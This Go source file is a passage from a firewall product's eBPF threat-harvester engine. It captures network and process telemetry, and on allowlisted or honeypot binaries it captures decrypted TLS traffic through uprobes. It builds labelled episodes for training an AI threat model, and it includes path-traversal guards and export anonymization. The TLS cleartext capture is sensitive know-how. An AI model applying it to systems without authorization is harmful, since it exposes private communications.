package engine

import (
	"archive/tar"
	"bufio"
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"math"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/cilium/ebpf"
	"github.com/cilium/ebpf/link"
	"github.com/cilium/ebpf/ringbuf"
	"github.com/klauspost/compress/zstd"

	axebpf "github.com/Eluvixos/eluvixos/apps/eluvixd/ebpf"
)

const (
	harvesterEvtNetSketch    uint8 = 1
	harvesterEvtNetPayload   uint8 = 2
	harvesterEvtProcExec     uint8 = 3
	harvesterEvtProcMemfd    uint8 = 4
	harvesterEvtTlsCleartext uint8 = 5

	harvesterAnomDarkPort     uint8 = 1 << 0
	harvesterAnomDnsEntropy   uint8 = 1 << 1
	harvesterAnomMemfdProc    uint8 = 1 << 2
	harvesterAnomWatchlistHit uint8 = 1 << 3
	harvesterAnomFirehose     uint8 = 1 << 4
	harvesterAnomTlsHello     uint8 = 1 << 5
	// Payload emitted only for feature derivation (DNS entropy /
	// TLS SNI); see threat_harvester_features.go.
	harvesterAnomFeaturePayload uint8 = 1 << 6

	maxPendingHarvesterFlows         = 8192
	maxInMemoryEpisodes              = 2000
	// Hunt S3-2: pinned episodes are exempt from quota eviction, so
	// the pinned set itself needs a hard bound. Wire-only dark-port
	// hits no longer pin at all (see FlushReadyFlows); this cap is
	// the backstop for corroborated gold / operator pins.
	maxPinnedEpisodes            = 1000
	maxRecentProcCgs             = 4096
	maxHarvesterIndexLen         = 64 << 20
	defaultHarvesterSpoolDir         = "/var/lib/eluvixos/threat-corpus"
	threatHarvesterMaskedPlaceholder = "********"
	harvesterDefaultSftSystem        = "You are EluvixOS Blackbox, an autonomous NGFW and Ring-0 eBPF threat reasoning model. Analyze the chronological telemetry episode, identify the MITRE ATT&CK technique and malicious/benign verdict, and emit the exact EluvixOS MCP containment tool call when warranted."
)

// errHarvesterBpfUnavailable marks the environment-level "Ring-0 eBPF
// attach is not possible here" outcome (unprivileged process, or dev
// mode without AXONWALL_DEV_EBPF=1). ApplyConfig tolerates exactly
// this error — the API/correlator keep working in dev mode and the
// failure stays visible via SnapshotStatus.BpfLoadError — while real
// attach/detach failures on a capable host are returned (R4-A-M3).
var errHarvesterBpfUnavailable = errors.New("unprivileged or dev mode without AXONWALL_DEV_EBPF=1; Ring-0 eBPF attach skipped (pipeline & simulator active)")

// Hunt S3-14: process-wide episode sequence so IDs are unique even
// for flows first seen in the same millisecond with identical ports.
var harvesterEpisodeSeq atomic.Uint64

func nextHarvesterEpisodeID(firstSeen time.Time) string {
	seq := harvesterEpisodeSeq.Add(1)
	return fmt.Sprintf("ep-%d-%08x", firstSeen.UnixNano()/1e6, uint32(seq*2654435761))
}

// Hardcoded control-plane daemons that MUST NEVER have TLS uprobes attached.
var excludedUprobeBinaries = map[string]bool{
	"axonwalld":    true,
	"eluvixd":      true,
	"sshd":         true,
	"eluvix":       true,
	"eluvix-brain": true,
	"slapd":      true,
	"vault":      true,
	"minio":      true,
	"k3s":        true,
	"containerd": true,
	"systemd":    true,
	"postgres":   true,
	"postgresql": true,
}

type ThreatTeacherLlmConfig struct {
	Enabled         bool   `json:"enabled"`
	Endpoint        string `json:"endpoint"`
	Model           string `json:"model"`
	ApiKey          string `json:"apiKey,omitempty"`
	MaxCallsPerHour int    `json:"maxCallsPerHour"`
	// R4-A-M7: when false (default) the teacher prompt is anonymized
	// with the same Crypto-PAn anonymizer as the export path. Set
	// explicitly to send raw IPs/SNI/CausalDsl to the teacher
	// endpoint (only for a local/trusted teacher).
	AllowRawTelemetry bool `json:"allowRawTelemetry,omitempty"`
	AllowLoopback     bool `json:"allowLoopback,omitempty"`
}

type ThreatFleetShipperConfig struct {
	Enabled      bool   `json:"enabled"`
	Endpoint     string `json:"endpoint"`
	Region       string `json:"region"`
	Bucket       string `json:"bucket"`
	Prefix       string `json:"prefix"`
	AccessKey    string `json:"accessKey,omitempty"`
	SecretKey    string `json:"secretKey,omitempty"`
	UsePathStyle bool   `json:"usePathStyle"`
	// R4-A-L6: explicit operator opt-in for a plaintext http:// S3
	// endpoint (e.g. local MinIO over HTTP). Default false: the
	// shipper refuses plaintext endpoints instead of silently
	// shipping the corpus readable on the wire.
	AllowPlaintextEndpoint bool   `json:"allowPlaintextEndpoint,omitempty"`
	AllowLoopback          bool   `json:"allowLoopback,omitempty"`
	LastShippedAt          string `json:"lastShippedAt,omitempty"`
	LastShippedKey         string `json:"lastShippedKey,omitempty"`
	LastError              string `json:"lastError,omitempty"`
}

type ThreatHarvesterConfig struct {
	Enabled                bool                     `json:"enabled"`
	CaptureMode            string                   `json:"captureMode"` // "adaptive" | "firehose" | "honeypot_only"
	WatchedInterfaces      []string                 `json:"watchedInterfaces"`
	FirehoseInterfaces     []string                 `json:"firehoseInterfaces"`
	FirehoseNamespaces     []string                 `json:"firehoseNamespaces"`
	CanaryPorts            []int                    `json:"canaryPorts"`
	MaxPayloadBytes        int                      `json:"maxPayloadBytes"`
	CorrelationWindowSec   int                      `json:"correlationWindowSec"`
	BenignSampleRate       float64                  `json:"benignSampleRate"`
	SpoolDir               string                   `json:"spoolDir"`
	MaxSpoolGb             int                      `json:"maxSpoolGb"`
	PinGoldEpisodes        bool                     `json:"pinGoldEpisodes"`
	EnableTlsUprobes       bool                     `json:"enableTlsUprobes"`
	AutoHoneypotTlsUprobes bool                     `json:"autoHoneypotTlsUprobes"`
	TlsUprobeAllowlist     []string                 `json:"tlsUprobeAllowlist"`
	AnonymizeOnExport      bool                     `json:"anonymizeOnExport"`
	AnonymizationSalt      string                   `json:"anonymizationSalt,omitempty"`
	TeacherLlm             ThreatTeacherLlmConfig   `json:"teacherLlm"`
	FleetShipper           ThreatFleetShipperConfig `json:"fleetShipper"`
}

func DefaultThreatHarvesterConfig() ThreatHarvesterConfig {
	return ThreatHarvesterConfig{
		Enabled:                false,
		CaptureMode:            "adaptive",
		WatchedInterfaces:      []string{},
		FirehoseInterfaces:     []string{},
		FirehoseNamespaces:     []string{},
		CanaryPorts:            []int{23, 2323, 3389, 4444, 5900, 6379, 9200, 27017},
		MaxPayloadBytes:        4096,
		CorrelationWindowSec:   45,
		BenignSampleRate:       0.005,
		SpoolDir:               defaultHarvesterSpoolDir,
		MaxSpoolGb:             10,
		PinGoldEpisodes:        true,
		EnableTlsUprobes:       false,
		AutoHoneypotTlsUprobes: true,
		TlsUprobeAllowlist:     []string{},
		AnonymizeOnExport:      true,
		TeacherLlm: ThreatTeacherLlmConfig{
			Enabled:         false,
			Endpoint:        "http://127.0.0.1:4100/v1/chat/completions",
			Model:           "qwen2.5-14b-instruct",
			MaxCallsPerHour: 30,
		},
		FleetShipper: ThreatFleetShipperConfig{
			Enabled:      false,
			Region:       "us-east-1",
			Bucket:       "axonwall-threat-corpus",
			Prefix:       "nodes/",
			UsePathStyle: true,
		},
	}
}

func normalizeThreatHarvesterConfig(cfg ThreatHarvesterConfig) ThreatHarvesterConfig {
	def := DefaultThreatHarvesterConfig()
	if cfg.CaptureMode != "adaptive" && cfg.CaptureMode != "firehose" && cfg.CaptureMode != "honeypot_only" {
		cfg.CaptureMode = def.CaptureMode
	}
	if cfg.CanaryPorts == nil {
		cfg.CanaryPorts = def.CanaryPorts
	}
	if cfg.MaxPayloadBytes <= 0 {
		cfg.MaxPayloadBytes = def.MaxPayloadBytes
	}
	if cfg.MaxPayloadBytes > 65536 {
		cfg.MaxPayloadBytes = 65536
	}
	if cfg.CorrelationWindowSec <= 0 {
		cfg.CorrelationWindowSec = def.CorrelationWindowSec
	}
	if cfg.CorrelationWindowSec > 300 {
		cfg.CorrelationWindowSec = 300
	}
	if cfg.BenignSampleRate < 0 {
		cfg.BenignSampleRate = 0
	}
	if cfg.BenignSampleRate > 1.0 {
		cfg.BenignSampleRate = 1.0
	}
	if strings.TrimSpace(cfg.SpoolDir) == "" {
		cfg.SpoolDir = def.SpoolDir
	}
	if cfg.MaxSpoolGb <= 0 {
		cfg.MaxSpoolGb = def.MaxSpoolGb
	}
	if cfg.WatchedInterfaces == nil {
		cfg.WatchedInterfaces = []string{}
	}
	if cfg.FirehoseInterfaces == nil {
		cfg.FirehoseInterfaces = []string{}
	}
	if cfg.FirehoseNamespaces == nil {
		cfg.FirehoseNamespaces = []string{}
	}
	if cfg.TlsUprobeAllowlist == nil {
		cfg.TlsUprobeAllowlist = []string{}
	}
	if strings.TrimSpace(cfg.TeacherLlm.Endpoint) == "" {
		cfg.TeacherLlm.Endpoint = def.TeacherLlm.Endpoint
	}
	if strings.TrimSpace(cfg.TeacherLlm.Model) == "" {
		cfg.TeacherLlm.Model = def.TeacherLlm.Model
	}
	if cfg.TeacherLlm.MaxCallsPerHour <= 0 {
		cfg.TeacherLlm.MaxCallsPerHour = def.TeacherLlm.MaxCallsPerHour
	}
	if strings.TrimSpace(cfg.FleetShipper.Region) == "" {
		cfg.FleetShipper.Region = def.FleetShipper.Region
	}
	if strings.TrimSpace(cfg.FleetShipper.Bucket) == "" {
		cfg.FleetShipper.Bucket = def.FleetShipper.Bucket
	}
	return cfg
}

func canonicalizeUprobeCandidatePath(raw string) (cleaned string, resolved string) {
	trimmed := strings.TrimSpace(raw)
	if trimmed == "" {
		return "", ""
	}
	cleaned = filepath.Clean(trimmed)
	if target, err := filepath.EvalSymlinks(cleaned); err == nil && target != "" {
		return cleaned, target
	}
	if target, err := resolveEvalSymlinksWithTail(cleaned); err == nil && target != "" {
		return cleaned, target
	}
	return cleaned, cleaned
}

func isExcludedUprobePath(p string) bool {
	trimmed := strings.TrimSpace(p)
	if trimmed == "" {
		return false
	}
	lowerFull := strings.ToLower(trimmed)
	baseExe := strings.ToLower(filepath.Base(trimmed))
	if baseExe == "." || baseExe == "/" {
		baseExe = ""
	}
	for excluded := range excludedUprobeBinaries {
		if baseExe == excluded {
			return true
		}
		if baseExe != "" && strings.HasPrefix(baseExe, excluded+"-") {
			return true
		}
		if strings.Contains(lowerFull, "/"+excluded+"/") {
			return true
		}
	}
	return false
}

// IsBinaryAllowedForTlsUprobe enforces strict safety gating on TLS cleartext uprobes.
// Control-plane daemons (axonwalld, sshd, eluvix, vault, slapd, minio, k3s, containerd, systemd)
// are unconditionally rejected even via symlinks, wildcards, or allowlist entries.
func IsBinaryAllowedForTlsUprobe(exePath, comm string, allowlist []string, isHoneypot, autoHoneypot bool) bool {
	rawExe, resolvedExe := canonicalizeUprobeCandidatePath(exePath)
	normComm := strings.ToLower(strings.TrimSpace(comm))

	if rawExe == "" {
		// Hunt S3-11: comm alone never authorizes capture.
		return false
	}
	for excluded := range excludedUprobeBinaries {
		if normComm == excluded || (normComm != "" && strings.HasPrefix(normComm, excluded+"-")) {
			return false
		}
	}
	if isExcludedUprobePath(rawExe) || isExcludedUprobePath(resolvedExe) {
		return false
	}
	if isHoneypot && autoHoneypot {
		return true
	}

	// Hunt S3-11: allowlist entries match the exact resolved
	// executable path only. Basename/comm matching let any binary
	// that happened to share a name with an allowlisted entry
	// (e.g. /tmp/client vs /opt/app/client) receive plaintext
	// SSL_write capture. Bare names are not paths and never match.
	for _, entry := range allowlist {
		clean := strings.TrimSpace(entry)
		if clean == "" || clean == "*" || !filepath.IsAbs(clean) {
			continue // Never honor dangerous wildcards or bare names
		}
		rawEntry, resolvedEntry := canonicalizeUprobeCandidatePath(clean)
		if isExcludedUprobePath(rawEntry) || isExcludedUprobePath(resolvedEntry) {
			continue
		}
		if (rawExe != "" && (rawExe == rawEntry || rawExe == resolvedEntry)) ||
			(resolvedExe != "" && (resolvedExe == rawEntry || resolvedExe == resolvedEntry)) {
			return true
		}
	}
	return false
}

type ThreatEpisode struct {
	ID              string `json:"id"`
	CreatedAt       string `json:"createdAt"`
	TimestampUnixMs int64  `json:"timestampUnixMs"`
	LabelTier       string `json:"labelTier"`    // "gold_malicious" | "silver_malicious" | "benign_sampled" | "unlabeled_anomaly"
	ReviewStatus    string `json:"reviewStatus"` // "pending" | "approved_malicious" | "marked_benign" | "pinned_gold"
	Pinned          bool   `json:"pinned"`
	// R4-A-M5: true for episodes built by InjectSimulatedEpisode.
	// Simulated episodes exercise the pipeline but are not real
	// telemetry: they are excluded from the exported training corpus
	// (ExportCorpusTarZst / ShipCorpusToS3) so test data can never
	// poison a model as labelled ground truth.
	Simulated          bool     `json:"simulated,omitempty"`
	SatelliteID        string   `json:"satelliteId,omitempty"`
	Site               string   `json:"site,omitempty"`
	VerdictScore       float64  `json:"verdictScore"`
	OracleSources      []string `json:"oracleSources"`
	MitreAttack        []string `json:"mitreAttack"`
	SrcIP              string   `json:"srcIp"`
	DstIP              string   `json:"dstIp"`
	SrcPort            uint16   `json:"srcPort"`
	DstPort            uint16   `json:"dstPort"`
	Proto              uint8    `json:"proto"`
	ProtoName          string   `json:"protoName"`
	PktCount           uint32   `json:"pktCount"`
	ByteCount          uint64   `json:"byteCount"`
	DurationMs         float64  `json:"durationMs"`
	DnsEntropy         float64  `json:"dnsEntropy"`
	JA4T               string   `json:"ja4t"`
	SNI                string   `json:"sni,omitempty"`
	CgroupID           uint64   `json:"cgroupId"`
	ProcComm           string   `json:"procComm,omitempty"`
	ProcPid            uint32   `json:"procPid,omitempty"`
	MemfdExec          bool     `json:"memfdExec"`
	RedactionCount     int      `json:"redactionCount"`
	PktSizes           []int16  `json:"pktSizes"`
	IatUs              []uint32 `json:"iatUs"`
	ScrubbedPayload    string   `json:"scrubbedPayload,omitempty"`
	CausalDsl          string   `json:"causalDsl"`
	ReasoningTrace     string   `json:"reasoningTrace"`
	RecommendedMcpTool string   `json:"recommendedMcpTool,omitempty"`
	SpoolBytes         int64    `json:"spoolBytes"`
}

type ThreatHarvesterStats struct {
	PacketsSeen        uint64 `json:"packetsSeen"`
	Tier0Events        uint64 `json:"tier0Events"`
	Tier1PayloadEvents uint64 `json:"tier1PayloadEvents"`
	RingbufDrops       uint64 `json:"ringbufDrops"`
	DarkPortHits       uint64 `json:"darkPortHits"`
	MemfdAlerts        uint64 `json:"memfdAlerts"`
	TlsUprobeEvents    uint64 `json:"tlsUprobeEvents"`
	TotalEpisodes      int    `json:"totalEpisodes"`
	GoldEpisodes       int    `json:"goldEpisodes"`
	SilverEpisodes     int    `json:"silverEpisodes"`
	BenignEpisodes     int    `json:"benignEpisodes"`
	PinnedEpisodes     int    `json:"pinnedEpisodes"`
	PendingReview      int    `json:"pendingReview"`
	RedactedSecrets    uint64 `json:"redactedSecrets"`
	// R4-A-L7: episodes FlushReadyFlows failed to record (spool
	// write failures). Surfaced here so a quietly shrinking corpus
	// is visible instead of silently under-reported.
	RecordFailures      uint64 `json:"recordFailures"`
	SpoolUsedBytes      int64  `json:"spoolUsedBytes"`
	SpoolQuotaBytes     int64  `json:"spoolQuotaBytes"`
	ZfsBacked           bool   `json:"zfsBacked"`
	BackpressureTripped bool   `json:"backpressureTripped"`
}

type ThreatHarvesterStatusSnapshot struct {
	Config                ThreatHarvesterConfig `json:"config"`
	BpfAttached           bool                  `json:"bpfAttached"`
	AttachedInterfaces    []string              `json:"attachedInterfaces"`
	ActiveHooks           []string              `json:"activeHooks"`
	ExcludedUprobeDaemons []string              `json:"excludedUprobeDaemons"`
	BpfLoadError          string                `json:"bpfLoadError,omitempty"`
	// R5-C-L1: attach failures tolerated at initial attach (see
	// ThreatHarvesterManager.attachErrors). Empty means the initial
	// attach was complete.
	AttachErrors []string             `json:"attachErrors,omitempty"`
	// Hunt S3-12: known coverage gaps, surfaced instead of silent.
	CoverageNotes []string             `json:"coverageNotes,omitempty"`
	Stats         ThreatHarvesterStats `json:"stats"`
	Timestamp    string               `json:"timestamp"`
}

type pendingFlowRecord struct {
	key          axebpf.ThreatHarvesterHarvesterFlowKey
	firstSeen    time.Time
	lastSeen     time.Time
	socketCookie uint64
	cgroupID     uint64
	pktCount     uint32
	byteCount    uint64
	pktSizes     [16]int16
	iatUs        [16]uint32
	ja4t         string
	sni          string
	procComm     string
	procPid      uint32
	procTid      uint32
	memfdExec    bool
	darkPortHit  bool
	watchlistHit bool
	// dnsEntropyHigh is the raw eBPF hint flag only; it is never
	// sufficient for the DNS oracle (see threat_harvester_dns.go).
	dnsEntropyHigh bool
	// Userspace-verified DNS evidence parsed from captured payloads.
	dnsQueries        int
	dnsTxtNullQueries int
	// Last counted DNS query identity, for retransmit dedupe.
	dnsLastTxID       uint16
	dnsLastQName      string
	dnsLastQType      uint16
	dnsEntropy        float64
	dnsMaxLabelLen    int
	dnsQName          string
	firehose          bool
	tlsCleartext      bool
	// ClientHello reassembly for SNI extraction; dropped once
	// the SNI is known or the stream is ruled out.
	tlsHelloBuf       []byte
	tlsHelloDone      bool
	// Last appended ClientHello chunk, for retransmit dedupe.
	tlsHelloLastChunk []byte
	redactions   int
	payloadBuf   bytes.Buffer
	timeline     []string
}

type ThreatHarvesterManager struct {
	mu           sync.RWMutex
	cfg          ThreatHarvesterConfig
	ebpfMgr      *EBPFManager
	lsmMgr       *LsmGuardManager
	vigilanteMgr *VigilanteManager
	mcpMgr       *McpTrafficManager

	objsMu      sync.RWMutex
	objs        axebpf.ThreatHarvesterObjects
	links       []link.Link
	ringReader  *ringbuf.Reader
	ringDone    chan struct{}
	bpfLoaded   bool
	bpfLoadErr  string
	attachedIfs []string
	activeHooks []string
	// R5-C-L1: attach failures tolerated at initial attach (a single
	// bad interface / tracepoint must not fail the whole harvester
	// start) are recorded here and surfaced in SnapshotStatus instead
	// of being swallowed silently.
	attachErrors []string

	// R4-A-M3: per-interface / per-binary attach bookkeeping so a
	// config change can detach removed interfaces (and uprobes) and
	// attach new ones instead of only attaching once. The links are
	// also tracked in m.links (closed by detachBpfLocked); the maps
	// are the reconcile index.
	tcxLinks        map[string][]link.Link
	uprobeLinks     map[string]link.Link
	uprobeExeIDs    map[string]axebpf.ThreatHarvesterHarvesterExeId
	uprobeHookNames map[string]string

	recordFailures atomic.Uint64 // R4-A-L7: cumulative RecordEpisode failures from FlushReadyFlows

	pendingMu     sync.Mutex
	pendingFlows  map[string]*pendingFlowRecord
	recentProcCgs map[uint64]procContextMeta

	episodes []ThreatEpisode

	stopCh              chan struct{}
	stopOnce            sync.Once
	workerOnce          sync.Once
	backpressureActive  atomic.Bool
	backpressureCooloff time.Time

	teacherMu       sync.Mutex
	teacherCallHist []time.Time

	eveOffset atomic.Int64

	// Test/override knobs (0 in production -> use MaxSpoolGb * 1GiB)
	spoolQuotaBytesOverride int64
}

type procContextMeta struct {
	comm      string
	pid       uint32
	memfd     bool
	updatedAt time.Time
}

func NewThreatHarvesterManager(ebpfMgr *EBPFManager, lsmMgr *LsmGuardManager, vigilanteMgr *VigilanteManager, mcpMgr *McpTrafficManager) *ThreatHarvesterManager {
	cfg := DefaultThreatHarvesterConfig()
	mgr := &ThreatHarvesterManager{
		cfg:             cfg,
		ebpfMgr:         ebpfMgr,
		lsmMgr:          lsmMgr,
		vigilanteMgr:    vigilanteMgr,
		mcpMgr:          mcpMgr,
		pendingFlows:    make(map[string]*pendingFlowRecord),
		recentProcCgs:   make(map[uint64]procContextMeta),
		episodes:        make([]ThreatEpisode, 0, 128),
		tcxLinks:        make(map[string][]link.Link),
		uprobeLinks:     make(map[string]link.Link),
		uprobeExeIDs:    make(map[string]axebpf.ThreatHarvesterHarvesterExeId),
		uprobeHookNames: make(map[string]string),
		stopCh:          make(chan struct{}),
	}
	mgr.loadIndexLocked()
	mgr.ensureBackgroundLoops()
	return mgr
}

func (m *ThreatHarvesterManager) ensureBackgroundLoops() {
	m.workerOnce.Do(func() {
		go m.correlationLoop()
	})
}

// Stop halts background harvester loops and detaches any loaded Ring-0 eBPF links.
func (m *ThreatHarvesterManager) Stop() {
	m.stopOnce.Do(func() {
		close(m.stopCh)
	})
	m.mu.Lock()
	handles := m.takeBpfHandlesLocked()
	m.mu.Unlock()
	finalizeHarvesterBpfDetach(handles)
}

func resolveEvalSymlinksWithTail(target string) (string, error) {
	clean := filepath.Clean(target)
	var tail []string
	cur := clean
	for {
		resolved, err := filepath.EvalSymlinks(cur)
		if err == nil {
			for i := len(tail) - 1; i >= 0; i-- {
				resolved = filepath.Join(resolved, tail[i])
			}
			return resolved, nil
		}
		if !os.IsNotExist(err) {
			return "", err
		}
		parent := filepath.Dir(cur)
		if parent == cur {
			return clean, nil
		}
		tail = append(tail, filepath.Base(cur))
		cur = parent
	}
}

func validateHarvesterSpoolDir(raw string) (string, error) {
	trimmed := rewriteLegacyAxonwallHostPath(strings.TrimSpace(raw))
	if trimmed == "" {
		trimmed = defaultHarvesterSpoolDir
	}
	if !filepath.IsAbs(trimmed) {
		return "", fmt.Errorf("harvester spoolDir %q must be an absolute path", trimmed)
	}
	for _, seg := range strings.Split(filepath.ToSlash(trimmed), "/") {
		if seg == ".." {
			return "", fmt.Errorf("harvester spoolDir %q must not contain '..'", trimmed)
		}
	}
	resolved, err := resolveEvalSymlinksWithTail(trimmed)
	if err != nil {
		return "", fmt.Errorf("harvester spoolDir %q resolution failed: %w", trimmed, err)
	}
	allowedRoots := []string{"/var/lib/eluvixos", "/mnt"}
	if tmpDir := os.TempDir(); tmpDir != "" {
		if resolvedTmp, err := resolveEvalSymlinksWithTail(tmpDir); err == nil {
			allowedRoots = append(allowedRoots, resolvedTmp)
		} else {
			allowedRoots = append(allowedRoots, filepath.Clean(tmpDir))
		}
	}
	for _, root := range allowedRoots {
		if resolved == root || strings.HasPrefix(resolved, root+string(os.PathSeparator)) {
			return resolved, nil
		}
	}
	return "", fmt.Errorf("harvester spoolDir %q (%s) must reside under /var/lib/eluvixos, /mnt, or temp dir", trimmed, resolved)
}

func (m *ThreatHarvesterManager) indexFilePathLocked() string {
	return filepath.Join(m.cfg.SpoolDir, "episodes-index.json")
}

func (m *ThreatHarvesterManager) episodeZstPathLocked(id string) string {
	return filepath.Join(m.cfg.SpoolDir, "episodes", id+".jsonl.zst")
}

func (m *ThreatHarvesterManager) episodeParquetPathLocked(id string) string {
	return filepath.Join(m.cfg.SpoolDir, "episodes", id+".parquet")
}

// validThreatEpisodeID admits only the server-generated episode ID
// shapes (`ep-<millis>`, `ep-<millis>-<hex>`, `sim-<scenario>-<millis>`).
// R4-A-L1: ReviewEpisode used to take the id straight from API JSON
// into filepath.Join, so `../../x` escaped the spool dir and the
// delete action could remove arbitrary *.jsonl.zst / *.parquet files.
var validThreatEpisodeIDRe = regexp.MustCompile(`^(ep-[0-9]+(-[0-9a-f]{1,8})?|sim-[a-z0-9-]+-[0-9]+)$`)

func validThreatEpisodeID(id string) bool {
	return validThreatEpisodeIDRe.MatchString(id)
}

func (m *ThreatHarvesterManager) loadIndexLocked() {
	idxPath := m.indexFilePathLocked()
	fi, err := os.Stat(idxPath)
	if err != nil || fi.Size() == 0 {
		return
	}
	// Hunt S3-15: a poisoned/oversized index must not OOM the
	// daemon or smuggle episode IDs that escape the spool on the
	// evict/quota delete paths. Cap size and count, drop entries
	// whose ID is not a server-generated shape, and dedupe IDs.
	if fi.Size() > maxHarvesterIndexLen {
		log.Printf("[ThreatHarvester] spool index %s is %d bytes (cap %d); refusing to load it", idxPath, fi.Size(), maxHarvesterIndexLen)
		return
	}
	b, err := os.ReadFile(idxPath)
	if err != nil || len(b) == 0 {
		return
	}
	var loaded []ThreatEpisode
	if err := json.Unmarshal(b, &loaded); err != nil {
		log.Printf("[ThreatHarvester] spool index %s is corrupt (%v); starting with an empty episode list", idxPath, err)
		return
	}
	seen := make(map[string]bool, len(loaded))
	kept := make([]ThreatEpisode, 0, len(loaded))
	dropped := 0
	for _, ep := range loaded {
		if !validThreatEpisodeID(ep.ID) || seen[ep.ID] {
			dropped++
			continue
		}
		seen[ep.ID] = true
		kept = append(kept, ep)
	}
	if len(kept) > maxInMemoryEpisodes {
		dropped += len(kept) - maxInMemoryEpisodes
		kept = kept[len(kept)-maxInMemoryEpisodes:]
	}
	if dropped > 0 {
		log.Printf("[ThreatHarvester] dropped %d invalid/duplicate/over-cap episode(s) from spool index %s", dropped, idxPath)
	}
	m.episodes = kept
}

func (m *ThreatHarvesterManager) saveIndexLocked() error {
	if err := os.MkdirAll(filepath.Join(m.cfg.SpoolDir, "episodes"), 0750); err != nil {
		return err
	}
	b, err := json.MarshalIndent(m.episodes, "", "  ")
	if err != nil {
		return err
	}
	tmp := m.indexFilePathLocked() + ".tmp"
	if err := os.WriteFile(tmp, b, 0640); err != nil {
		return err
	}
	return os.Rename(tmp, m.indexFilePathLocked())
}

func isMountZfs(dir string) (bool, string) {
	data, err := os.ReadFile("/proc/self/mountinfo")
	if err != nil {
		return false, ""
	}
	abs, err := filepath.Abs(dir)
	if err != nil {
		abs = filepath.Clean(dir)
	}
	bestLen := -1
	bestFs := ""
	bestSrc := ""
	for _, line := range strings.Split(string(data), "\n") {
		parts := strings.Split(line, " - ")
		if len(parts) != 2 {
			continue
		}
		left := strings.Fields(parts[0])
		right := strings.Fields(parts[1])
		if len(left) < 5 || len(right) < 2 {
			continue
		}
		mnt := filepath.Clean(left[4])
		matches := abs == mnt || (mnt == "/" && strings.HasPrefix(abs, "/")) || (mnt != "/" && strings.HasPrefix(abs, mnt+"/"))
		if matches && len(mnt) > bestLen {
			bestLen = len(mnt)
			bestFs = right[0]
			bestSrc = right[1]
		}
	}
	return bestFs == "zfs", bestSrc
}

func (m *ThreatHarvesterManager) ensureSpoolStorageLocked() {
	dir := m.cfg.SpoolDir
	_ = os.MkdirAll(filepath.Join(dir, "episodes"), 0750)
	if os.Geteuid() != 0 {
		return
	}
	zfsBacked, parentDs := isMountZfs(filepath.Dir(dir))
	if !zfsBacked || parentDs == "" || !validPoolDatasetRegex.MatchString(parentDs) {
		return
	}
	childDs := parentDs + "/threat-corpus"
	if _, err := exec.LookPath("zfs"); err != nil {
		return
	}
	if err := exec.Command("zfs", "list", "-H", "-o", "name", childDs).Run(); err != nil {
		quotaProp := fmt.Sprintf("refquota=%dG", m.cfg.MaxSpoolGb)
		_ = exec.Command("zfs", "create", "-p",
			"-o", "compression=zstd",
			"-o", "atime=off",
			"-o", quotaProp,
			"-o", "mountpoint="+dir,
			childDs,
		).Run()
		_ = os.MkdirAll(filepath.Join(dir, "episodes"), 0750)
	}
}

func (m *ThreatHarvesterManager) quotaLimitBytesLocked() int64 {
	if m.spoolQuotaBytesOverride > 0 {
		return m.spoolQuotaBytesOverride
	}
	gb := m.cfg.MaxSpoolGb
	if gb <= 0 {
		gb = 10
	}
	return int64(gb) * 1024 * 1024 * 1024
}

func (m *ThreatHarvesterManager) computeSpoolBytesLocked() int64 {
	var total int64
	_ = filepath.Walk(m.cfg.SpoolDir, func(_ string, info os.FileInfo, err error) error {
		if err == nil && info != nil && !info.IsDir() {
			total += info.Size()
		}
		return nil
	})
	return total
}

// ApplyConfig reconciles config, spool ZFS/directory quota, and eBPF attachment state.
func (m *ThreatHarvesterManager) ApplyConfig(rawJSON []byte) error {
	var nextCfg ThreatHarvesterConfig
	if len(bytes.TrimSpace(rawJSON)) > 0 {
		if err := json.Unmarshal(rawJSON, &nextCfg); err != nil {
			return fmt.Errorf("invalid threat harvester config JSON: %w", err)
		}
	} else {
		nextCfg = DefaultThreatHarvesterConfig()
	}
	nextCfg = normalizeThreatHarvesterConfig(nextCfg)
	validatedSpool, err := validateHarvesterSpoolDir(nextCfg.SpoolDir)
	if err != nil {
		return err
	}
	nextCfg.SpoolDir = validatedSpool

	var pendingDetach *harvesterBpfHandles
	defer func() {
		if pendingDetach != nil {
			finalizeHarvesterBpfDetach(*pendingDetach)
		}
	}()

	m.mu.Lock()
	defer m.mu.Unlock()

	if nextCfg.TeacherLlm.ApiKey == threatHarvesterMaskedPlaceholder {
		nextCfg.TeacherLlm.ApiKey = m.cfg.TeacherLlm.ApiKey
	}
	if nextCfg.FleetShipper.AccessKey == threatHarvesterMaskedPlaceholder {
		nextCfg.FleetShipper.AccessKey = m.cfg.FleetShipper.AccessKey
	}
	if nextCfg.FleetShipper.SecretKey == threatHarvesterMaskedPlaceholder {
		nextCfg.FleetShipper.SecretKey = m.cfg.FleetShipper.SecretKey
	}
	if nextCfg.AnonymizationSalt == threatHarvesterMaskedPlaceholder {
		nextCfg.AnonymizationSalt = m.cfg.AnonymizationSalt
	}

	oldSpool := m.cfg.SpoolDir
	m.cfg = nextCfg
	if nextCfg.SpoolDir != oldSpool {
		m.loadIndexLocked()
	}
	m.ensureSpoolStorageLocked()

	if !nextCfg.Enabled {
		h := m.takeBpfHandlesLocked()
		pendingDetach = &h
		return nil
	}

	if err := m.syncOrAttachBpfLocked(); err != nil {
		m.bpfLoadErr = err.Error()
		// R4-A-M3: a real attach/detach failure is now returned
		// instead of swallowed — the operator changed the watched
		// interfaces and the API must not claim success while the
		// new interfaces are not harvested. Only the
		// environment-level "no BPF here" outcome stays tolerated
		// (dev mode keeps the API/correlator functional).
		if errors.Is(err, errHarvesterBpfUnavailable) {
			log.Printf("[ThreatHarvester] Warning configuring Ring-0 eBPF hooks: %v", err)
			return nil
		}
		return fmt.Errorf("threat harvester eBPF attach/detach failed: %w", err)
	}
	m.bpfLoadErr = ""
	return nil
}

// SetEnabled enables or disables the harvester, attaching or detaching
// the Ring-0 eBPF hooks. It is the wiring point for the
// ebpf-threat-harvester plugin toggle (R4-A-M4): it returns the attach
// error instead of reporting success while nothing runs. On failure the
// enabled flag is rolled back so the manager state matches reality.
func (m *ThreatHarvesterManager) SetEnabled(enabled bool) error {
	var pendingDetach *harvesterBpfHandles
	defer func() {
		if pendingDetach != nil {
			finalizeHarvesterBpfDetach(*pendingDetach)
		}
	}()

	m.mu.Lock()
